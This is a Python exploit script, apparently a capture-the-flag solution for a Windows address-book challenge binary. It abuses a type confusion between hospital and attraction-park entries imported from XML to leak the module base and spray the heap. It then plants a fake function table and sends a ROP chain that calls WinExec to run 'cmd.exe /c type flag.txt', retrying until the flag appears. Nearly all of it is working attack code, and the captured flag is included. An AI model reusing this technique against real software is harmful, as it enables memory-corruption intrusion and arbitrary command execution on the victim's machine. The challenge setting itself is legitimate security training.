import os
import re
import ctypes
import platform
#platform.machine = lambda: "x86_64"
from ptrlib import *
from pwn import pause
from struct import unpack_from

import argparse

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), "address_book.exe")
CMDLINE = [BIN]
CWD = os.path.dirname(BIN)

pe = PE(CMDLINE[0])


def parse_args():
    parser = argparse.ArgumentParser(prog="Exploit")
    parser.add_argument("-r", "--remote", action="store_true")
    parser.add_argument("-d", "--debug", action="store_true")
    parser.add_argument("-l", "--local", action="store_true")
    return parser.parse_args()


ARGS = parse_args()

class Exploit:
    LOCAL_HOST = "127.0.0.1"
    LOCAL_PORT = 1234
    REMOTE_HOST = "challenges.challenge-ecw.eu" 
    REMOTE_PORT = 1042
    IO_TIMEOUT = 15

    PERSON_TYPE         = 1
    SHOP_TYPE           = 2
    HOSPITAL_TYPE       = 3
    POLICE_TYPE         = 4
    FIRE_TYPE           = 5
    ASSOCIATION_TYPE    = 6
    ATTRACTION_TYPE     = 7
    GARDEN_TYPE         = 8

    def __init__(self) -> None:
        if ARGS.remote:
            self.io = Socket(self.REMOTE_HOST, self.REMOTE_PORT)
        elif ARGS.local:
            self.io = Socket(self.LOCAL_HOST, self.LOCAL_PORT)
        else:
            self.io = Process(CMDLINE, cwd=CWD)
            if ARGS.debug:
                print(self.io.pid)
                pause()
        self._install_timeouts()

    def _install_timeouts(self) -> None:
        """Bound every recv so a crashed target raises instead of hanging forever."""
        tube = self.io
        sendlineafter = tube.sendlineafter
        recvuntil = tube.recvuntil

        def _sendlineafter(delim, data, blocksize=4096, regex=None, timeout=self.IO_TIMEOUT):
            return sendlineafter(delim, data, blocksize, regex, timeout)

        def _recvuntil(delim, blocksize=4096, regex=None, timeout=self.IO_TIMEOUT,
                       drop=False, consume=True):
            return recvuntil(delim, blocksize, regex, timeout, drop, consume)

        tube.sendlineafter = _sendlineafter
        tube.recvuntil = _recvuntil

    def new_entry_type(self, entry_type: int):
        self.io.sendlineafter(b"8. Exit\r\n", b'1')
        self.io.sendlineafter(b"8. Garden\r\n", str(entry_type).encode())

    def print_entry(self, name: bytes) -> bytes:
        self.io.sendlineafter(b"8. Exit\r\n", b'3')
        self.io.sendlineafter(b"Name ? ", name)
        return self.io.recvuntil(b"Choose an action", drop=True)
    
    def update_entry(self, name: bytes):
        self.io.sendlineafter(b"8. Exit\r\n", b'4')
        self.io.sendlineafter(b"Name ? ", name)
    
    def remove_entry(self, name: bytes):
        self.io.sendlineafter(b"8. Exit\r\n", b'5')
        self.io.sendlineafter(b"Name ? ", name)

    def export_to_xml(self):
        self.io.sendlineafter(b"8. Exit\r\n", b'6')

    def import_from_xml(self, xml_data: bytes):
        self.io.sendlineafter(b"8. Exit\r\n", b'7')
        self.io.sendlineafter(b"Enter xml:\r\n", xml_data)

    def new_person(self, name: bytes, address: bytes, phone: bytes):
        self.new_entry_type(self.PERSON_TYPE)
        self.io.sendlineafter(b"Name (first & last) ? ", name)
        self.io.sendlineafter(b"Address ? ", address)
        self.io.sendlineafter(b"Phone number ? ", phone)
    
    def new_shop(self, name: bytes, address: bytes, phone: bytes, open_time: bytes, business: bytes):
        self.new_entry_type(self.SHOP_TYPE)
        self.io.sendlineafter(b"Name ? ", name)
        self.io.sendlineafter(b"Address ? ", address)
        self.io.sendlineafter(b"Phone number ? ", phone)
        self.io.sendlineafter(b"Opening time ? ", open_time)
        self.io.sendlineafter(b"Business type ? ", business)
    
    def _assert_hospital(self, surface: int, bed_num: int, operating_room_num: int):
        assert surface <= 0x3500, "Max surface size for hospital is 0x3500"
        assert bed_num >= 15, "Min bed number is 15"
        assert bed_num <= 1000, "Max bed number is 1000"
        assert operating_room_num <= 6, "Max operating room is 6"

    def register_hospital(self, id: int, name: bytes, director: bytes, address: bytes,
                     phone: bytes, open_time: bytes, surface: int, bed_num: int,
                     emergency_bed_num: int, operating_room_num: int, awards: bytes,
                     cured: int, dead: int, lost: int):
        self._assert_hospital(surface, bed_num, operating_room_num)
        xml_data = b'<?xml version ="1.0" encoding="utf-8" ?>\n'
        xml_data += b"<register>"
        xml_data += b'<hospital id="' + str(id).encode() + b'">'
        xml_data += b"<name>" + name + b"</name>"
        xml_data += b"<director>" + director + b"</director>"
        xml_data += b"<address>" + address + b"</address>"
        xml_data += b"<phone>" + phone + b"</phone>"
        xml_data += b"<opening>" + open_time + b"</opening>"
        xml_data += b"<surface>" + str(surface).encode() + b"</surface>"
        xml_data += b"<total_bed>" + str(bed_num).encode() + b"</total_bed>"
        xml_data += b"<emergency_bed>" + str(emergency_bed_num).encode() + b"</emergency_bed>"
        xml_data += b"<operating_room>" + str(operating_room_num).encode() + b"</operating_room>"
        xml_data += b"<awards>" + awards + b"</awards>"
        xml_data += b"<cured>" + str(cured).encode() + b"</cured>"
        xml_data += b"<dead>" + str(dead).encode() + b"</dead>"
        xml_data += b"<lost>" + str(lost).encode() + b"</lost>"
        xml_data += b"</hospital>"
        xml_data += b"</register>"
        self.import_from_xml(xml_data=xml_data)

    def new_hospital(self, name: bytes, director: bytes, address: bytes,
                     phone: bytes, open_time: bytes, surface: int, bed_num: int,
                     emergency_bed_num: int, operating_room_num: int, awards: bytes,
                     cured: int, dead: int, lost: int):
        self._assert_hospital(surface, bed_num, operating_room_num)
        self.new_entry_type(self.HOSPITAL_TYPE)
        self.io.sendlineafter(b"Name ? ", name)
        self.io.sendlineafter(b"Director ? ", director)
        self.io.sendlineafter(b"Address ? ", address)
        self.io.sendlineafter(b"Phone number ? ", phone)
        self.io.sendlineafter(b"Opening time ? ", open_time)
        self.io.sendlineafter(b"Surface ? ", str(surface).encode())
        self.io.sendlineafter(b"Total bed ? ", str(bed_num).encode())
        self.io.sendlineafter(b"Nb emergency bed ? ", str(emergency_bed_num).encode())
        self.io.sendlineafter(b"Nb operating room ? ", str(operating_room_num).encode())
        self.io.sendlineafter(b"Awards ? ", awards)
        self.io.sendlineafter(b"Nb cured ? ", str(cured).encode())
        self.io.sendlineafter(b"Nb dead ? ", str(dead).encode())
        self.io.sendlineafter(b"Nb lost ? ", str(lost).encode())

    def _assert_attraction_park(self, surface: int, attraction_num: int):
        assert surface <= 0x6500, "Max surface size for attraction park is 0x6500"
        assert attraction_num >= 5, "Min attraction number is 5"
        assert attraction_num <= 112, "Max attraction number is 112"

    def register_attraction_park(self, id: int, name: bytes, director: bytes, address: bytes,
                            phone: bytes, open_time: bytes, surface: int, attraction_num: int):
        self._assert_attraction_park(surface, attraction_num)
        xml_data = b'<?xml version ="1.0" encoding="utf-8" ?>\n'
        xml_data += b'<register>'
        xml_data += b'<attraction_park id="' + str(id).encode() + b'">'
        xml_data += b"<name>" + name + b"</name>"
        xml_data += b"<director>" + director + b"</director>"
        xml_data += b"<address>" + address + b"</address>"
        xml_data += b"<phone>" + phone + b"</phone>"
        xml_data += b" <opening>" + open_time + b"</opening>"
        xml_data += b"<surface>" + str(surface).encode() + b"</surface>"
        xml_data += b"<nb_attraction>" + str(attraction_num).encode() + b"</nb_attraction>"
        xml_data += b"</attraction_park>"
        xml_data += b"</register>"
        self.import_from_xml(xml_data=xml_data)

    def new_attraction_park(self, name: bytes, director: bytes, address: bytes,
                            phone: bytes, open_time: bytes, surface: int, attraction_num: int):
        self._assert_attraction_park(surface, attraction_num)
        self.new_entry_type(self.ATTRACTION_TYPE)
        self.io.sendlineafter(b"Name ? ", name)
        self.io.sendlineafter(b"Director ? ", director)
        self.io.sendlineafter(b"Address ? ", address)
        self.io.sendlineafter(b"Phone number ? ", phone)
        self.io.sendlineafter(b"Opening time ? ", open_time)
        self.io.sendlineafter(b"Surface ? ", str(surface).encode())
        self.io.sendlineafter(b"Nb attractions ? ", str(attraction_num).encode())

    def update_attraction_park(self, old_name: bytes, name: bytes, director: bytes, address: bytes,
                            phone: bytes, open_time: bytes, surface: int, attraction_num: int, extra: bytes):
        self.update_entry(old_name)
        self.io.sendlineafter(b" ? ", name)
        self.io.sendlineafter(b" ? ", director)
        self.io.sendlineafter(b" ? ", address)
        self.io.sendlineafter(b" ? ", phone)
        self.io.sendlineafter(b" ? ", open_time)
        self.io.sendlineafter(b" ? ", str(surface).encode())
        self.io.sendlineafter(b" ? ", str(attraction_num).encode().ljust(8, b'\0') + extra)

    def update_police_station(self, old_name: bytes, name: bytes, address: bytes,
                            phone: bytes, open_time: bytes, police_man_num: bytes):
        #self.update_entry(old_name)
        self.io.sendlineafter(b" ? ", name)
        self.io.sendlineafter(b" ? ", address)
        self.io.sendlineafter(b" ? ", phone)
        self.io.sendlineafter(b" ? ", open_time)
        self.io.sendlineafter(b" ? ", police_man_num)

    def update_person(self, old_name: bytes, name: bytes, address: bytes, phone: bytes):
        self.update_entry(old_name)
        self.io.sendlineafter(b" ? ", name)
        self.io.sendlineafter(b" ? ", address)
        self.io.sendlineafter(b" ? ", phone)

    def get_hospital_leak(self, entry_output: bytes):
        entry_data = entry_output.replace(b" ", b"")
        low_word = entry_data.split(b"cured:")[1]
        low_word = int(low_word[:low_word.find(b"\r\n\t")])
        mid_word = entry_data.split(b"dead:")[1]
        mid_word = int(mid_word[:mid_word.find(b"\r\n\t")])
        high_word = entry_data.split(b"lost:")[1]
        high_word = int(high_word[:high_word.find(b"\r\n\t")])
        return (high_word << 0x20) | (mid_word << 0x10) | low_word

    def interactive(self):
        self.io.interactive()

    def close(self):
        self.io.close()

"""
RECAP:

Type confusion between Hospital (0x2975) and Attraction park (0x2795) when load with XML.
Attraction park is loaded with Hospital type so the entry is processed as an Hospital entry.
"""

# Optional: ECW_BASE=0x7ff6baca0000 lets you reuse a module base leaked from a
# previous run in the same boot (the base is stable for a boot session).
BASE_OVERRIDE = int(os.environ["ECW_BASE"], 16) if os.environ.get("ECW_BASE") else None

# The heap Feng Shui occasionally misses; retry the whole attempt until it lands.
MAX_ATTEMPTS = int(os.environ.get("ECW_ATTEMPTS", "5"))

# The leak phase needs a valid-looking (NUL-free) pointer, but its value is
# irrelevant: the type confusion leaks the real module base from heap memory.
BOOTSTRAP_PTR = 0x7ff7f51cbc88


def leak_module_base(proc):
    """Recover the runtime image base through the hospital/attraction type confusion."""
    data = b""
    for _ in range(0x100):
        proc.register_attraction_park(1, b'A'*0x8, b'B'*8,
                                      b'C'*0x44 + p64(BOOTSTRAP_PTR)[:6],
                                      b'D'*8, b'E'*8, 1, 5)
        data = proc.print_entry(b'A'*8)
        if data:
            break
    if b"Awards:" not in data:
        raise RuntimeError("module base leak failed")
    awards = data[data.find(b"Awards:              ") + len(b"Awards:              "):].split(b"\r\n\t")[0]
    return u64(awards.ljust(8, b'\0')) << 0x10


def spawn_local_process():
    """Create an Exploit bound to a local process, ignoring --local/--remote."""
    proc = Exploit.__new__(Exploit)
    proc.io = Process(CMDLINE, cwd=CWD)
    proc._install_timeouts()
    return proc


def resolve_base():
    if BASE_OVERRIDE:
        return BASE_OVERRIDE
    if ARGS.remote:
        return 0x7ff7e9d90000
    # Leak in a throwaway process: an entry created before the base is known
    # embeds a bogus gadget pointer, and any later update of that entry
    # dereferences it and crashes. The image base is stable within a boot, so
    # the clean process shares the leaked base.
    leaker = spawn_local_process()
    try:
        return leak_module_base(leaker)
    finally:
        leaker.close()


def exploit_once(base, winexec):
    """One full exploitation attempt on a fresh target. Returns its output."""
    io = Exploit()
    try:
        stack_lift = base + 0xbc88  # add rsp, 0x38 ; ret

        for _ in range(0x100):
            io.register_attraction_park(1, b'A'*0x8, b'B'*8,
                                        b'C'*0x44 + p64(stack_lift)[:6],
                                        b'D'*8, b'E'*8, 1, 5)
            if io.print_entry(b'A'*8):
                break
        else:
            raise RuntimeError("attraction entry never became printable")

        SPRAY_SIZE = 0x28

        # spray person entries to get a person entry pointer under the confused one
        for _ in range(SPRAY_SIZE):
            io.new_person(b'X'*0x20, b'B'*99, b'C'*15)

        entry_after_spray = io.print_entry(b'A'*8)
        if b"cured:" not in entry_after_spray:
            raise RuntimeError("heap spray failed: no person entry leaked")
        person_entry = io.get_hospital_leak(entry_after_spray)
        print("person_entry @ %#x" % person_entry)

        ptr_fill = b""
        ptr_fill += b'X'*8 + p64(person_entry + 0x20)
        # person_entry + 0x20 points here
        ptr_fill += p64(base + 0x6370)
        ptr_fill += p64(0x4242424242424242)
        ptr_fill += p64(0x4343434343434343) + b"cmd.exe /c type flag.txt"

        # replace the content of all person entries with the fake manage_fns
        for _ in range(SPRAY_SIZE):
            io.update_person(b'X'*0x20, ptr_fill, b'B'*99, b'C'*15)

        def pop_rcx(x):
            return p64(base + 0x2f8e) + p64(x)  # pop rcx ; ret

        cmd_str = person_entry + 0x38

        rp = b''
        rp += b'A'*8
        rp += pop_rcx(cmd_str)
        rp += p64(winexec)
        rp += b'A'*8

        # call police_station_update with the overflow
        io.export_to_xml()
        io.update_police_station(b'A'*8, b'blank', b'blank', b'blank', b'blank',
                                 b'8'.ljust(8, b' ') + rp)

        # Drain whatever the spawned command prints (e.g. the flag).
        out = b""
        try:
            while True:
                chunk = io.io.recv(4096, timeout=3)
                if not chunk:
                    break
                out += chunk
        except Exception:
            pass
        return out
    finally:
        io.close()


def main():
    try:
        with open(os.path.join(CWD, "flag.txt"), "rb") as f:
            flag = f.read().strip()
    except OSError:
        flag = None

    pe.address = resolve_base()
    print("pe_base      @ %#x" % pe.address)

    # Resolve WinExec at runtime for local runs. Windows maps system DLLs at the
    # same base address in every process for a given boot, so the address in
    # this Python process is also valid inside the target. This replaces the
    # hardcoded kernel32 base/offset that only matched the original challenge
    # infrastructure (and was wrong on other Windows builds).
    if ARGS.remote:
        winexec = 0x7ff8583c0000 + 0x1280
    else:
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        winexec = ctypes.cast(kernel32.WinExec, ctypes.c_void_p).value
    print("WinExec      @ %#x" % winexec)

    for attempt in range(1, MAX_ATTEMPTS + 1):
        if attempt > 1:
            print("[*] retry %d/%d" % (attempt, MAX_ATTEMPTS))
        try:
            out = exploit_once(pe.address, winexec)
        except Exception as e:
            print("[!] attempt %d failed: %s" % (attempt, e))
            continue

        if out:
            print(out.decode(errors="replace"))

        text = out.decode(errors="replace")
        match = re.search(r"ECW\{[^}\r\n]*\}", text)
        if match:
            print("[+] FLAG: %s" % match.group(0))
            return 0
        if flag and flag in out:
            print("[+] FLAG: %s" % flag.decode(errors="replace"))
            return 0
        if not flag and out:
            print("[+] success (command executed, no flag.txt to compare)")
            return 0
        print("[!] attempt %d did not retrieve the flag" % attempt)

    print("[!] all %d attempts failed" % MAX_ATTEMPTS)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())

# ECW{1'M_S0_S0_C0NFUS3D_*-*}